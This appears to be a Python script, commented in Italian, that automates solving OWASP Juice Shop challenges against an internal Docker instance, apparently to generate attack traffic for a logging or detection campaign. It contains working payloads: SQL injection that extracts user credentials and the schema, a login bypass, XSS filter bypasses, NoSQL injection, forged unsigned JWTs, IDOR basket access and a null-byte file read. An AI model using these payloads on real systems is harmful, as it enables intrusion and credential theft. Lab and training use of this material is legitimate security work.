#!/usr/bin/env python3
"""Challenge OWASP Juice Shop risolvibili solo lato server via HTTP.

Ogni richiesta usa esclusivamente l'origine dell'URL ricevuto (rete Docker
interna), non segue redirect e invia `X-Forwarded-For` con l'IP attaccante.
Il timeout per richiesta arriva da `CHALLENGE_TIMEOUT_SEC` in `config.env`.
"""

from __future__ import annotations

import base64
import csv
import json
import math
import os
import re
import sys
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable
from urllib.parse import urlencode, urlsplit

import requests

# Stesse colonne di registro_richieste_<run>.csv (D27), scritte qui per le
# richieste interne delle challenge senza duplicare il formato nella campagna.
REQUEST_LOG_COLUMNS = ("timestamp_utc", "ip", "metodo", "path", "user_agent")


class ChallengeError(RuntimeError):
    """Errore logico di una challenge (es. risposta senza token)."""


def _timeout() -> float:
    """Legge il timeout obbligatorio da config.env/ambiente."""
    raw = os.environ.get("CHALLENGE_TIMEOUT_SEC", "").strip()
    if not raw:
        raise RuntimeError("variabile d'ambiente mancante o vuota: CHALLENGE_TIMEOUT_SEC")
    try:
        value = float(raw)
    except ValueError as exc:
        raise RuntimeError(f"CHALLENGE_TIMEOUT_SEC non è un numero: {exc}") from exc
    if not math.isfinite(value) or value <= 0:
        raise RuntimeError(f"CHALLENGE_TIMEOUT_SEC deve essere > 0: {raw}")
    return value


def _repeats() -> int:
    """Legge da config.env quante volte ripetere ogni challenge (più richieste)."""
    raw = os.environ.get("CHALLENGE_REPEATS", "").strip()
    if not raw:
        raise RuntimeError("variabile d'ambiente mancante o vuota: CHALLENGE_REPEATS")
    try:
        value = int(raw)
    except ValueError as exc:
        raise RuntimeError(f"CHALLENGE_REPEATS non è un intero: {exc}") from exc
    if value < 1:
        raise RuntimeError(f"CHALLENGE_REPEATS deve essere >= 1: {raw}")
    return value


def _origin(url: str) -> str:
    """Estrae solo scheme://netloc: il path passato dalla campagna non conta."""
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https") or not parts.netloc:
        raise ValueError(f"URL non valido (serve http(s)://host): {url!r}")
    return f"{parts.scheme}://{parts.netloc}"


def _url(origin: str, path: str, params: dict[str, Any] | None = None) -> str:
    """Costruisce un endpoint sull'origine interna, mai su host esterni."""
    url = f"{origin}{path}"
    if params:
        url = f"{url}?{urlencode(params)}"
    return url


def _new_session() -> requests.Session:
    """Sessione per challenge: stessa sessione/IP tra i passi multi-step."""
    return requests.Session()


def _request_log_path() -> str:
    """File temporaneo dove la campagna raccoglie le richieste dell'episodio."""
    return os.environ.get("CHALLENGE_REQUEST_LOG_FILE", "").strip()


def _append_request_log(url: str, ip: str, method: str, user_agent: str) -> None:
    """Accoda una richiesta d'attacco al registro richieste dell'episodio (UTC)."""
    log_path = _request_log_path()
    if not log_path:
        return
    parts = urlsplit(url)
    path = parts.path + (f"?{parts.query}" if parts.query else "")
    timestamp = datetime.now(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")
    path_obj = Path(log_path)
    path_obj.parent.mkdir(parents=True, exist_ok=True)
    new_file = not path_obj.exists() or path_obj.stat().st_size == 0
    with path_obj.open("a", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle, lineterminator="\n")
        if new_file:
            writer.writerow(REQUEST_LOG_COLUMNS)
        writer.writerow((timestamp, ip, method, path, user_agent))


def _request(
    session: requests.Session,
    method: str,
    url: str,
    ip: str,
    timeout: float,
    body: str | None = None,
    headers: dict[str, str] | None = None,
) -> requests.Response:
    """Invia una richiesta interna senza redirect, con X-Forwarded-For e UA D27."""
    req_headers = {"X-Forwarded-For": ip}
    user_agent = os.environ.get("ATTACK_USER_AGENT", "").strip()
    if user_agent:
        # UA univoco dell'episodio, forzato anche sulle richieste delle challenge.
        req_headers["User-Agent"] = user_agent
    if headers:
        req_headers.update(headers)
    kwargs: dict[str, Any] = {"timeout": timeout, "allow_redirects": False}
    if body is not None:
        # Body già serializzato per supportare il JSON con chiavi duplicate (HPP).
        req_headers.setdefault("Content-Type", "application/json")
        kwargs["data"] = body
    response = session.request(method, url, headers=req_headers, **kwargs)
    _append_request_log(url, ip, method, user_agent)
    return response


def _json_object(resp: requests.Response) -> dict[str, Any]:
    try:
        data = resp.json()
    except ValueError as exc:
        raise ChallengeError(f"risposta non JSON (status={resp.status_code})") from exc
    if not isinstance(data, dict):
        raise ChallengeError(f"JSON inatteso (status={resp.status_code})")
    return data


def _user_email(ip: str, suffix: str) -> str:
    """Email deterministica per IP: le run ripetute rifanno login sullo stesso account."""
    safe_ip = re.sub(r"[^0-9A-Za-z]+", "-", ip).strip("-") or "attacker"
    return f"challenger-{suffix}-{safe_ip}@example.com"


def _register_user(
    session: requests.Session, origin: str, ip: str, timeout: float, email: str,
) -> int:
    password = "Challenge-Passw0rd!"
    body = json.dumps({"email": email, "password": password, "passwordRepeat": password})
    resp = _request(session, "POST", _url(origin, "/api/Users"), ip, timeout, body=body)
    # 201 alla prima run; 400/409 se l'account esiste già, il login successivo decide.
    return resp.status_code


def _login_user(
    session: requests.Session, origin: str, ip: str, timeout: float, email: str,
) -> tuple[str, int, int]:
    password = "Challenge-Passw0rd!"
    body = json.dumps({"email": email, "password": password})
    resp = _request(session, "POST", _url(origin, "/rest/user/login"), ip, timeout, body=body)
    if resp.status_code != 200:
        raise ChallengeError(f"login fallito (status={resp.status_code})")
    data = _json_object(resp)
    auth = data.get("authentication")
    if not isinstance(auth, dict):
        raise ChallengeError("login senza authentication nella risposta")
    token = auth.get("token")
    if not isinstance(token, str) or not token:
        raise ChallengeError("login senza token nella risposta")
    try:
        bid = int(auth.get("bid"))
    except (TypeError, ValueError) as exc:
        raise ChallengeError("login senza bid valido nella risposta") from exc
    return token, bid, resp.status_code


def _fresh_user(
    session: requests.Session, origin: str, ip: str, timeout: float, suffix: str,
) -> tuple[str, int, list[int]]:
    email = _user_email(ip, suffix)
    register_code = _register_user(session, origin, ip, timeout, email)
    token, bid, login_code = _login_user(session, origin, ip, timeout, email)
    return token, bid, [register_code, login_code]


def _captcha_fields(
    session: requests.Session, origin: str, ip: str, timeout: float,
) -> tuple[dict[str, Any], int]:
    """Recupera captchaId e soluzione dal captcha come documentato."""
    resp = _request(session, "GET", _url(origin, "/rest/captcha/"), ip, timeout)
    if resp.status_code != 200:
        return {}, resp.status_code
    data = _json_object(resp)
    fields: dict[str, Any] = {}
    if "captchaId" in data:
        fields["captchaId"] = data["captchaId"]
    if "answer" in data:
        fields["captcha"] = data["answer"]
    return fields, resp.status_code


def _statuses(codes: list[int]) -> str:
    return "status=" + ",".join(str(code) for code in codes)


def _single_get(origin: str, ip: str, timeout: float, path: str) -> str:
    session = _new_session()
    resp = _request(session, "GET", _url(origin, path), ip, timeout)
    return _statuses([resp.status_code])


# --------------------------------------------------------------------------
# config (A02 Security Misconfiguration / info_disclosure)
# --------------------------------------------------------------------------

def _ch_config_confidential_document(origin: str, ip: str, timeout: float) -> str:
    # Directory /ftp esposta: il documento riservato è scaricabile via HTTP.
    return _single_get(origin, ip, timeout, "/ftp/acquisitions.md")


def _ch_config_metrics(origin: str, ip: str, timeout: float) -> str:
    # Endpoint Prometheus /metrics lasciato esposto sull'istanza interna.
    return _single_get(origin, ip, timeout, "/metrics")


def _ch_config_unhandled_error(origin: str, ip: str, timeout: float) -> str:
    # Endpoint inesistente: l'errore non gestito espone dettagli server-side.
    return _single_get(origin, ip, timeout, "/rest/qwertz")


def _ch_config_developer_backup(origin: str, ip: str, timeout: float) -> str:
    # Poison Null Byte URL-encoded (.md come estensione ammessa dal filtro).
    return _single_get(origin, ip, timeout, "/ftp/package.json.bak%2500.md")


def _ch_config_language_file(origin: str, ip: str, timeout: float) -> str:
    # File di traduzione Klingon rimasto accessibile fuori dalla produzione.
    return _single_get(origin, ip, timeout, "/i18n/tlh_AA.json")


def _ch_config_access_log(origin: str, ip: str, timeout: float) -> str:
    # La pagina indica /support/logs: prima la directory, poi il log esposto.
    session = _new_session()
    listing = _request(session, "GET", _url(origin, "/support/logs/"), ip, timeout)
    codes = [listing.status_code]
    text = getattr(listing, "text", "") or ""
    match = re.search(r"access\.log[^\"'<>\s]*", text)
    filename = match.group(0) if match else "access.log"
    log_resp = _request(
        session, "GET", _url(origin, f"/support/logs/{filename}"), ip, timeout,
    )
    codes.append(log_resp.status_code)
    return _statuses(codes)


# --------------------------------------------------------------------------
# access (A01 Broken Access Control / broken_access)
# --------------------------------------------------------------------------

def _ch_access_product_link(origin: str, ip: str, timeout: float) -> str:
    # PUT senza controllo di ruolo sulla descrizione del prodotto O-Saft (id 9).
    session = _new_session()
    description = '<a href="https://owasp.slack.com" target="_blank">More...</a>'
    body = json.dumps({"description": description})
    resp = _request(session, "PUT", _url(origin, "/api/Products/9"), ip, timeout, body=body)
    return _statuses([resp.status_code])


def _ch_access_feedback_another_user(origin: str, ip: str, timeout: float) -> str:
    # Feedback anonimo con UserId arbitrario: impersona un altro utente.
    session = _new_session()
    captcha, captcha_status = _captcha_fields(session, origin, ip, timeout)
    payload: dict[str, Any] = {
        "comment": "Feedback left in another user's name",
        "rating": 5,
        "UserId": 1,
    }
    payload.update(captcha)
    resp = _request(
        session, "POST", _url(origin, "/api/Feedbacks"), ip, timeout, body=json.dumps(payload),
    )
    return _statuses([captcha_status, resp.status_code])


def _ch_access_all_orders(origin: str, ip: str, timeout: float) -> str:
    # Inject nel parametro Order ID: restituisce gli ordini di tutti gli utenti.
    path = "/rest/track-order/'%20%7C%7C%20true%20%7C%7C%20"
    return _single_get(origin, ip, timeout, path)


def _ch_access_view_basket(origin: str, ip: str, timeout: float) -> str:
    # Due account reali: il token del primo legge il carrello del secondo (IDOR).
    session = _new_session()
    token_a, _, codes_a = _fresh_user(session, origin, ip, timeout, "a")
    _, bid_b, codes_b = _fresh_user(session, origin, ip, timeout, "b")
    resp = _request(
        session, "GET", _url(origin, f"/rest/basket/{bid_b}"), ip, timeout,
        headers={"Authorization": f"Bearer {token_a}"},
    )
    return _statuses(codes_a + codes_b + [resp.status_code])


def _ch_access_put_product_basket(origin: str, ip: str, timeout: float) -> str:
    # HPP con due BasketId nello stesso JSON: proprio per la validazione, altrui per l'azione.
    session = _new_session()
    token_a, bid_a, codes_a = _fresh_user(session, origin, ip, timeout, "a")
    _, bid_b, codes_b = _fresh_user(session, origin, ip, timeout, "b")
    body = f'{{"ProductId":14,"BasketId":"{bid_a}","quantity":1,"BasketId":"{bid_b}"}}'
    resp = _request(
        session, "POST", _url(origin, "/api/BasketItems"), ip, timeout,
        body=body, headers={"Authorization": f"Bearer {token_a}"},
    )
    return _statuses(codes_a + codes_b + [resp.status_code])


def _ch_access_redirect_bypass(origin: str, ip: str, timeout: float) -> str:
    # Open redirect: l'URL esterno resta solo parametro, la richiesta va all'origine interna.
    target = "http://kimminich.de?pwned=https://github.com/juice-shop/juice-shop"
    session = _new_session()
    resp = _request(
        session, "GET", _url(origin, "/redirect", {"to": target}), ip, timeout,
    )
    return _statuses([resp.status_code])


# --------------------------------------------------------------------------
# auth (A07 Authentication Failures / auth_failure)
# --------------------------------------------------------------------------

def _login_credentials(origin: str, ip: str, timeout: float, email: str, password: str) -> str:
    session = _new_session()
    body = json.dumps({"email": email, "password": password})
    resp = _request(session, "POST", _url(origin, "/rest/user/login"), ip, timeout, body=body)
    return _statuses([resp.status_code])


def _ch_auth_admin_default(origin: str, ip: str, timeout: float) -> str:
    # Credenziali admin predefinite e non cambiate prima della campagna.
    return _login_credentials(origin, ip, timeout, "admin@juice-sh.op", "admin123")


def _ch_auth_mc_safesearch(origin: str, ip: str, timeout: float) -> str:
    # Password del video "Protect Ya' Passwordz" (Mr. Noodles -> Mr. N00dles).
    return _login_credentials(origin, ip, timeout, "mc.safesearch@juice-sh.op", "Mr. N00dles")


def _ch_auth_amy(origin: str, ip: str, timeout: float) -> str:
    # Password padding: K1f più i 21 punti del pattern documentato.
    return _login_credentials(
        origin, ip, timeout, "amy@juice-sh.op", "K1f.....................",
    )


def _reset_password(
    origin: str, ip: str, timeout: float, email: str, answer: str,
) -> str:
    session = _new_session()
    question = _request(
        session, "GET", _url(origin, "/rest/user/security-question", {"email": email}),
        ip, timeout,
    )
    body = json.dumps({
        "email": email,
        "answer": answer,
        "new": "Challenge-Passw0rd!",
        "repeat": "Challenge-Passw0rd!",
    })
    resp = _request(
        session, "POST", _url(origin, "/rest/user/reset-password"), ip, timeout, body=body,
    )
    return _statuses([question.status_code, resp.status_code])


def _ch_auth_reset_jim(origin: str, ip: str, timeout: float) -> str:
    # Meccanismo Forgot Password con risposta di sicurezza di Jim (Samuel).
    return _reset_password(origin, ip, timeout, "jim@juice-sh.op", "Samuel")


def _ch_auth_reset_bender(origin: str, ip: str, timeout: float) -> str:
    # Meccanismo Forgot Password con risposta di sicurezza di Bender.
    return _reset_password(origin, ip, timeout, "bender@juice-sh.op", "Stop'n'Drop")


def _b64url_encode_json(value: dict[str, Any]) -> str:
    raw = json.dumps(value, separators=(",", ":")).encode("utf-8")
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _b64url_decode_json(part: str) -> dict[str, Any]:
    padded = part + "=" * (-len(part) % 4)
    try:
        raw = base64.urlsafe_b64decode(padded.encode("ascii"))
        data = json.loads(raw)
    except (ValueError, UnicodeDecodeError) as exc:
        raise ChallengeError(f"JWT non decodificabile: {exc}") from exc
    if not isinstance(data, dict):
        raise ChallengeError("JWT con payload non oggetto")
    return data


def _ch_auth_forge_jwt(origin: str, ip: str, timeout: float) -> str:
    # Token `alg: none` con email altrui, poi richiesta autenticata con lo stesso IP.
    session = _new_session()
    token, _, codes = _fresh_user(session, origin, ip, timeout, "jwt")
    parts = token.split(".")
    if len(parts) < 2:
        raise ChallengeError("JWT di login non valido")
    header = _b64url_decode_json(parts[0])
    payload = _b64url_decode_json(parts[1])
    header["alg"] = "none"
    payload["email"] = "jwtn3d@juice-sh.op"
    forged = f"{_b64url_encode_json(header)}.{_b64url_encode_json(payload)}."
    resp = _request(
        session, "GET", _url(origin, "/rest/user/whoami"), ip, timeout,
        headers={"Authorization": f"Bearer {forged}"},
    )
    codes.append(resp.status_code)
    return _statuses(codes)


# --------------------------------------------------------------------------
# injection (A05 Injection / sqli_union: SQLi, XSS, API injection)
# --------------------------------------------------------------------------

def _search(origin: str, ip: str, timeout: float, query: str) -> str:
    session = _new_session()
    resp = _request(
        session, "GET", _url(origin, "/rest/products/search", {"q": query}), ip, timeout,
    )
    return _statuses([resp.status_code])


def _ch_injection_sqli_users(origin: str, ip: str, timeout: float) -> str:
    # UNION SELECT sulla ricerca prodotti (10 colonne) per esfiltrare le credenziali.
    query = (
        "qwert')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9', '10' "
        "FROM Users--"
    )
    return _search(origin, ip, timeout, query)


def _ch_injection_sqli_schema(origin: str, ip: str, timeout: float) -> str:
    # UNION SELECT su sqlite_master (10 colonne) per leggere lo schema del database.
    query = (
        "qwert')) UNION SELECT sql, '2', '3', '4', '5', '6', '7', '8', '9', '10' "
        "FROM sqlite_master--"
    )
    return _search(origin, ip, timeout, query)


def _ch_injection_sqli_login(origin: str, ip: str, timeout: float) -> str:
    # Login SQL injection sull'email per autenticarsi come amministratore.
    return _login_credentials(origin, ip, timeout, "admin@juice-sh.op'--", "x")


def _ch_injection_xss_client_bypass(origin: str, ip: str, timeout: float) -> str:
    # Payload XSS nell'email passando direttamente da /api/Users (salta la UI).
    session = _new_session()
    email = '<iframe src="javascript:alert(`xss`)">'
    body = json.dumps({"email": email, "password": "xss"})
    resp = _request(session, "POST", _url(origin, "/api/Users"), ip, timeout, body=body)
    return _statuses([resp.status_code])


def _ch_injection_xss_server_bypass(origin: str, ip: str, timeout: float) -> str:
    # Payload che aggira sanitize-html 1.4.2 sul campo comment del feedback.
    session = _new_session()
    captcha, captcha_status = _captcha_fields(session, origin, ip, timeout)
    payload: dict[str, Any] = {
        "comment": '<<script>Foo</script>iframe src="javascript:alert(`xss`)">',
        "rating": 5,
    }
    payload.update(captcha)
    resp = _request(
        session, "POST", _url(origin, "/api/Feedbacks"), ip, timeout, body=json.dumps(payload),
    )
    return _statuses([captcha_status, resp.status_code])


def _ch_injection_reviews_nosql(origin: str, ip: str, timeout: float) -> str:
    # NoSQL injection sul filtro PATCH delle recensioni con token utente reale.
    session = _new_session()
    token, _, codes = _fresh_user(session, origin, ip, timeout, "nosql")
    body = json.dumps({"id": {"$ne": -1}, "message": "NoSQL Injection!"})
    resp = _request(
        session, "PATCH", _url(origin, "/rest/products/reviews"), ip, timeout,
        body=body, headers={"Authorization": f"Bearer {token}"},
    )
    codes.append(resp.status_code)
    return _statuses(codes)


ChallengeFn = Callable[[str, str, float], str]

# Ogni gruppo mappa le challenge alla categoria OWASP coerente con campagna.py.
GROUPS: dict[str, tuple[tuple[str, ChallengeFn], ...]] = {
    "config": (
        ("confidential-document", _ch_config_confidential_document),
        ("metrics", _ch_config_metrics),
        ("unhandled-error", _ch_config_unhandled_error),
        ("developer-backup", _ch_config_developer_backup),
        ("language-file", _ch_config_language_file),
        ("access-log", _ch_config_access_log),
    ),
    "access": (
        ("product-link", _ch_access_product_link),
        ("feedback-another-user", _ch_access_feedback_another_user),
        ("all-orders", _ch_access_all_orders),
        ("view-basket", _ch_access_view_basket),
        ("put-product-other-basket", _ch_access_put_product_basket),
        ("redirect-bypass", _ch_access_redirect_bypass),
    ),
    "auth": (
        ("admin-default-credentials", _ch_auth_admin_default),
        ("mc-safesearch-credentials", _ch_auth_mc_safesearch),
        ("amy-credentials", _ch_auth_amy),
        ("reset-jim-password", _ch_auth_reset_jim),
        ("reset-bender-password", _ch_auth_reset_bender),
        ("forge-unsigned-jwt", _ch_auth_forge_jwt),
    ),
    "injection": (
        ("sqli-users-union", _ch_injection_sqli_users),
        ("sqli-schema-union", _ch_injection_sqli_schema),
        ("sqli-admin-login", _ch_injection_sqli_login),
        ("persisted-xss-client-bypass", _ch_injection_xss_client_bypass),
        ("persisted-xss-server-bypass", _ch_injection_xss_server_bypass),
        ("update-reviews-nosql", _ch_injection_reviews_nosql),
    ),
}


def _group_entries(group: str, slug: str | None = None) -> tuple[tuple[str, ChallengeFn], ...]:
    """Restituisce tutte le challenge del gruppo o solo lo slug richiesto."""
    entries = GROUPS[group]
    if slug is None:
        return entries
    selected = tuple(item for item in entries if item[0] == slug)
    if not selected:
        known = ", ".join(name for name, _ in entries)
        raise ChallengeError(f"challenge sconosciuta {slug!r} nel gruppo {group} (ammesse: {known})")
    return selected


def _run_group(
    group: str, origin: str, ip: str, timeout: float, slug: str | None, repeats: int
) -> None:
    """Esegue il gruppo (o una challenge) ripetuto; una fallita non interrompe le altre."""
    for name, fn in _group_entries(group, slug):
        for _ in range(repeats):
            try:
                outcome = fn(origin, ip, timeout)
            except requests.RequestException as exc:
                print(f"[challenges] {group}/{name} errore={exc}", file=sys.stderr)
                continue
            except ChallengeError as exc:
                print(f"[challenges] {group}/{name} errore={exc}", file=sys.stderr)
                continue
            print(f"[challenges] {group}/{name} {outcome}", file=sys.stderr)


def main(argv: list[str]) -> int:
    if len(argv) not in (3, 4):
        print("Uso: challenges.py <url> <ip> <gruppo> [challenge]", file=sys.stderr)
        return 2
    url, ip, group = argv[:3]
    slug = argv[3] if len(argv) == 4 else None
    if group not in GROUPS:
        allowed = ", ".join(GROUPS)
        print(f"[challenges] ERRORE: gruppo sconosciuto {group!r} (ammessi: {allowed})", file=sys.stderr)
        return 2
    if slug is not None:
        try:
            _group_entries(group, slug)
        except ChallengeError as exc:
            print(f"[challenges] ERRORE: {exc}", file=sys.stderr)
            return 2
    if not ip.strip():
        print("[challenges] ERRORE: IP attaccante mancante", file=sys.stderr)
        return 2
    try:
        origin = _origin(url)
    except ValueError as exc:
        print(f"[challenges] ERRORE: {exc}", file=sys.stderr)
        return 2
    try:
        timeout = _timeout()
    except RuntimeError as exc:
        print(f"[challenges] ERRORE: {exc}", file=sys.stderr)
        return 2
    try:
        repeats = _repeats()
    except RuntimeError as exc:
        print(f"[challenges] ERRORE: {exc}", file=sys.stderr)
        return 2
    _run_group(group, origin, ip, timeout, slug, repeats)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
